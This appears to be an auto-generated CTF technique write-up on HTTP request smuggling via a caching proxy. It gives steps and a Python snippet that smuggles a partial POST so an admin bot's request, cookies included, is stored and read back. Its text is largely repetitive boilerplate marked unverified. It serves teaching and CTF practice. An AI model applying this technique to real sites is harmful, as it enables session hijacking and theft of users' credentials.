# CTF Web - Client-Side Attacks - HTTP Request Smuggling via Cache Proxy

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-126957B31419DE30`
> Repository: ljagiello/ctf-skills
> Original path: ctf-web/client-side.md
> Source: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#http-request-smuggling-via-cache-proxy
> License: MIT
> Validation: unverified
> Verification: imported
> Category: web_exploitation

**Category:** `web_exploitation`
**Subcategory:** `general`
**Platform:** CTF Skills
**Difficulty:** 

## Description

1. Create cached resource (e.g., blog post) 2. Send request with cached URL + appended incomplete POST (large Content-Length, partial body) 3. Cache proxy returns cached response, doesn't consume POST body 4. Admin bot's next request bytes fill the POST body → stored on server 5. Read stored request to extract admin's cookies

## Concept

Apply the documented HTTP Request Smuggling via Cache Proxy technique when a challenge shows the same pattern.

## Objective

Apply the documented HTTP Request Smuggling via Cache Proxy technique when a challenge shows the same pattern.

## Validation Notes

Extracted from a public technique handbook; not independently executed. Static parse check: 1/1 snippets parsed; none executed.

## Indicators

- 1. Create cached resource (e.g., blog post) 2. Send request with cached URL + appended incomplete POST (large Content-Length, partial body) 3. Cache proxy returns cached response,
- HTTP Request Smuggling via Cache Proxy

## Tools

python

## Phases

### analysis: Recognize HTTP Request Smuggling via Cache Proxy

1. Create cached resource (e.g., blog post) 2. Send request with cached URL + appended incomplete POST (large Content-Length, partial body) 3. Cache proxy returns cached response, doesn't consume POST body 4. Admin bot's next request bytes fill the POST body → stored on server 5. Read stored request to extract admin's cookies

### exploitation: HTTP Request Smuggling via Cache Proxy

Apply the documented http request smuggling via cache proxy technique with challenge-specific parameters and inspect the result.

```python
inner_req = (
    f"POST /create HTTP/1.1\r\n"
    f"Host: {HOST}\r\n"
    f"Cookie: session={user_session}\r\n"
    f"Content-Length: 256\r\n"  # Large, but only partial body sent
    f"\r\n"
    f"content=LEAK_"  # Victim's request completes this
)
outer_req = (
    f"GET /cached-page HTTP/1.1\r\n"
    f"Content-Length: {len(inner_req)}\r\n"
    f"\r\n"
).encode() + inner_req
```

## Source

- Repository: `ljagiello/ctf-skills`
- Path: `ctf-web/client-side.md`
- Commit: `20d182d9377f0467830f314bb0f843cae4dbf55e`
- URL: https://github.com/ljagiello/ctf-skills/blob/20d182d9377f0467830f314bb0f843cae4dbf55e/ctf-web/client-side.md#http-request-smuggling-via-cache-proxy

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
